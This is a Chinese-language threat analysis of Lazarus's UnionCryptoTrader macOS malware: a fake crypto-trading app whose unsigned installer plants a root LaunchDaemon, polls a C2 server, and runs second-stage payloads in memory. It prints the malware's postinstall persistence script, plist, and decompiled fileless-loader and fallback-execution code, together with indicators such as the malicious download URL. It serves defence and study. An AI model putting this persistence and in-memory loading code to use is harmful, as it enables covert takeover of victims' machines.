# [APT] Lazarus组织UnionCryptoTrader伪装跨平台加密套利磁盘映像诱导运行无文件加载驻留更新器案

* **攻击类型**：APT 虚假加密货币交易平台社会工程诱导与 macOS 内存无文件加载器（伪造交易所客户端磁盘映像与 `.pkg` 安装包，诱导授予管理员 `root` 权限植入 LaunchDaemon，实现纯内存态加载执行远控二阶段载荷）
* **活跃时间与地区**：2019 年 12 月公开披露（安装包时间戳为 9 月 4 日 06:25；安全研究员 Dinesh Devadoss 于 2019 年 12 月 3 日在 Twitter 披露；Objective-See 动态监控时间戳为 `2019-12-05 20:14:28 +0000`） · 全球范围，重点针对加密货币交易所员工及管理员（归因朝鲜 Lazarus APT 组织；原文未披露具体受害人数与涉案金额）
* **涉事软件与样本**：
  * **恶意家族与内部代号**：`Lazarus Loader`（内部名称 `macloader`；代码签名标识符 `macloader-55554944ee2cb96a1f5132ce8788c3fe0dfe7392`，cdHash `8D204E5B7AE08E80B728DE675AEB8CC735CCF6E7`，`Signature=adhoc`，`TeamIdentifier=not set`）
  * **样本 MD5**：`6588d262529dc372c400bef8478c2eec`
  * **伪装官网与下载链接**："Union Trader Crypto"（`hxxps://unioncrypto.vip/`；VirusTotal 观测下载链接 `https://www.unioncrypto.vip/download/W6c2dq8By7luMhCmya2v97YeN`）
  * **安装包与释放文件**：`UnionCryptoTrader.dmg`（挂载卷 `/Volumes/UnionCryptoTrader`）、未签名安装器 `UnionCryptoTrader.pkg`（20,538,265 字节）、`/Applications/UnionCryptoTrader.app`、隐藏 plist `/Applications/UnionCryptoTrader.app/Contents/Resources/.vip.unioncrypto.plist`、隐藏二进制 `/Applications/UnionCryptoTrader.app/Contents/Resources/.unioncryptoupdater`
  * **持久化驻留路径**：`/Library/LaunchDaemons/vip.unioncrypto.plist`（Label `vip.unioncrypto.product`）、`/Library/UnionCrypto/unioncryptoupdater`（以 `root` 身份运行）
  * **C2 与兜底落盘路径**：`https://unioncrypto.vip/update`；内存加载失败时兜底释放 `/tmp/updater`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：搭建虚假交易平台官网并引流下载 DMG

* **行为序列与强迫交互**：
  1. **伪造加密交易品牌**：延续 Lazarus 组织针对加密货币交易所用户与管理员的 `AppleJeus` 惯用攻击脉络，攻击者首先搭建虚假加密货币交易平台网站 "Union Trader Crypto"（`unioncrypto.vip`）。
  2. **分发磁盘映像安装包**：诱导目标访问下载链接 `https://www.unioncrypto.vip/download/W6c2dq8By7luMhCmya2v97YeN`，下载名为 `UnionCryptoTrader.dmg` 的 macOS 磁盘映像。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 攻击者构建伪装的加密货币交易平台 "Union Trader Crypto"（`unioncrypto.vip`），以合法桌面交易应用为幌子诱导加密货币从业者及交易所管理员下载安装客户端 `UnionCryptoTrader.dmg`。

#### 阶段 2：挂载磁盘映像并诱导绕过未签名安装包警告

* **行为序列与强迫交互**：
  1. **挂载映像暴露 `.pkg` 安装器**：受害者挂载 `UnionCryptoTrader.dmg` 后（挂载点为 `/Volumes/UnionCryptoTrader`），卷内仅包含一个未签名的安装器包 `UnionCryptoTrader.pkg`（20,538,265 字节）。
  2. **触发并绕过 Gatekeeper 拦截弹窗**：由于 `UnionCryptoTrader.pkg` 没有任何有效开发者签名（unsigned），用户双击打开时 macOS 会弹出系统安全警告拦截提示；受害者按流程手动放行打开安装器。
* **真实诱骗原话 / 界面文案**：原文未逐字摘录系统警告弹窗的英文原句（报告以 `WhatsYourSign` 验证未签名状态并展示 macOS 拦截未签名包时的标准阻断弹窗）。

#### 阶段 3：安装流程诱导输入管理员密码提权与 `postinstall` 植入

* **行为序列与强迫交互**：
  1. **系统安装器索要管理员凭据**：因写入 `/Library/LaunchDaemons/` 需要 `root` 权限，macOS 安装器界面向用户弹出凭据认证框要求输入系统管理员密码。
  2. **执行 `postinstall` 隐藏部署脚本**：用户授权后，`UnionCryptoTrader.pkg` 内的 `postinstall` 脚本以 `uid=0`（`root`）权限静默完成以下操作：
     * 将应用资源目录内隐藏的 `.vip.unioncrypto.plist` 移动至 `/Library/LaunchDaemons/vip.unioncrypto.plist` 并执行 `chmod 644`；
     * 创建 `/Library/UnionCrypto` 目录；
     * 将隐藏的二进制 `.unioncryptoupdater`（`adhoc` 签名 Mach-O x86_64 可执行文件）移动至 `/Library/UnionCrypto/unioncryptoupdater`，执行 `chmod +x` 赋权后立即后台拉起 `/Library/UnionCrypto/unioncryptoupdater &`。
  3. **系统级开机自启驻留**：`vip.unioncrypto.plist` 中配置 `RunAtLoad` 为 `true`，使 `unioncryptoupdater` 在每次系统重启时自动以 `root` 权限恢复运行。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段安装界面中的定制文本（仅记录安装器在部署 LaunchDaemon 阶段向用户请求管理员凭据）。

#### 阶段 4：系统指纹回传与纯内存无文件二阶段载荷执行

* **行为序列与强迫交互**：
  1. **采集宿主唯一标识与系统版本**：`unioncryptoupdater` 的 `onRun()` 实例化 C++ 类 `Barbeque`，先后调用 `getDeviceSerial()`（通过 IOKit 查询 `IOPlatformExpertDevice` 的 `IOPlatformSerialNumber`）和 `getOSVersion()`（读取 `/System/Library/CoreServices/SystemVersion.plist` 拼接如 `"Mac OS X 10.14.5 (18F132)"` 字符串）。
  2. **构造鉴权参数并轮询 C2**：将当前时间戳 `time(0)` 与硬编码字符串 `"12GWAPCT1F0I1S14"` 拼接并构造 `auth_timestamp`、`auth_signature` 等参数，调用 `Barbeque::post()`（底层为 `libcurl`）向 `https://unioncrypto.vip/update` 发起回连；若服务器返回 `"0"`，则休眠 10 分钟（`sleep(0x258)` 即 600 秒）后再次轮询。
  3. **AES 解密与纯内存加载执行（Fileless Execution）**：若服务端下发载荷，程序先进行 Base64 解码与 `aes_decrypt_cbc` 解密，随后在 `load_from_memory` 中通过 `mmap` 申请可读可写可执行内存（`PROT_READ | PROT_WRITE | PROT_EXEC`），在 `memory_exec2` 中调用 Apple API `NSCreateObjectFileImageFromMemory` 与 `NSLinkModule` 在内存中直接映射并链接 Mach-O 镜像；接着调用 `find_macho` 搜索 `MH_MAGIC_64`（`0xfeedfacf`）并定位 `LC_MAIN` 加载命令（`0x80000028`），直接跳转至入口偏移执行二阶段远控代码，全程不落盘以规避文件监控取证。
  4. **磁盘兜底执行机制**：若内存加载返回非 0 失败状态，程序自动切换为备用分支，将解密后的载荷写入 `/tmp/updater`，通过 `chmod("/tmp/updater", 0x1ff)` 赋权并由 `system()` 传参执行，随后调用 `unlink("/tmp/updater")` 擦除磁盘文件。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **`UnionCryptoTrader.pkg` 持久化部署脚本（`postinstall`）与 plist 配置**：
```sh
#!/bin/sh
mv /Applications/UnionCryptoTrader.app/Contents/Resources/.vip.unioncrypto.plist \
   /Library/LaunchDaemons/vip.unioncrypto.plist
chmod 644 /Library/LaunchDaemons/vip.unioncrypto.plist
mkdir /Library/UnionCrypto
mv /Applications/UnionCryptoTrader.app/Contents/Resources/.unioncryptoupdater \
   /Library/UnionCrypto/unioncryptoupdater
chmod +x /Library/UnionCrypto/unioncryptoupdater
/Library/UnionCrypto/unioncryptoupdater &
```
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" ...>
<plist version="1.0">
<dict>
    <key>Label</key>
    <string>vip.unioncrypto.product</string>
    <key>ProgramArguments</key>
    <array>
        <string>/Library/UnionCrypto/unioncryptoupdater</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
</dict>
</plist>
```
* **设备信息采集与 C2 认证构造（反编译伪代码）**：
```c
// 获取设备序列号
rax = IOServiceMatching("IOPlatformExpertDevice");
rax = IOServiceGetMatchingService(r15, rax);
if (rax != 0x0) {
    rbx = CFStringGetCString(
        IORegistryEntryCreateCFProperty(rax, @"IOPlatformSerialNumber", **_kCFAllocatorDefault, 0x0),
        r14, 0x20, 0x8000100) != 0x0 ? 0x1 : 0x0;
    IOObjectRelease(rax);
}

// 构造时间戳与硬编码密钥拼接串
sprintf(&var_130, "%ld", time(0x0));
rax = sprintf(&var_1B0, "%s%s", &var_130, "12GWAPCT1F0I1S14");
```
* **AES 解密与内存无文件 Mach-O 加载及磁盘兜底逻辑**：
```c
aes_decrypt_cbc(0x0, r15, rdx, rcx, &var_40);
memcpy(&var_C0, r15, 0x80);
rbx = rbx + 0x90;
r14 = r14 - 0x90;
rax = _load_from_memory(rbx, r14, &var_C0, rcx, &var_40, r9);

// 内存加载失败时的 /tmp/updater 兜底执行与擦除
if (rax != 0x0) {
    fwrite(rbx, r14, 0x1, fopen("/tmp/updater", "wb"));
    fclose(rax);
    chmod("/tmp/updater", 0x1ff);
    sprintf(&var_4C0, "%s %s", "/tmp/updater", &var_C0);
    rax = system(&var_4C0);
    unlink("/tmp/updater");
}
```
```c
int _load_from_memory(int arg0, int arg1, int arg2, int arg3, int arg4, int arg5) {
    rax = mmap(0x0, arg1, 0x7, 0x1001, 0xffffffffffffffff, 0x0); // RWX 内存页
    if (rax != 0xffffffffffffffff) {
        memcpy(rax, r15, r12);
        r14 = _memory_exec2(rax, r12, r14);
        munmap(rax, r12);
        rax = r14;
    } else {
        rax = 0xffffffffffffffff;
    }
    return rax;
}

int _memory_exec2(int arg0, int arg1, int arg2) {
    ...
    rax = NSCreateObjectFileImageFromMemory(rdi, rsi, &var_58);
    rax = NSLinkModule(var_58, "core", 0x3);
    // 随后通过 find_macho 定位 0xfeedfacf (MH_MAGIC_64) 与 0x80000028 (LC_MAIN) 入口偏移并调用
}
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [The Mac Malware of 2019: Lazarus UnionCryptoTrader Analysis](https://objective-see.org/blog/blog_0x53.html)
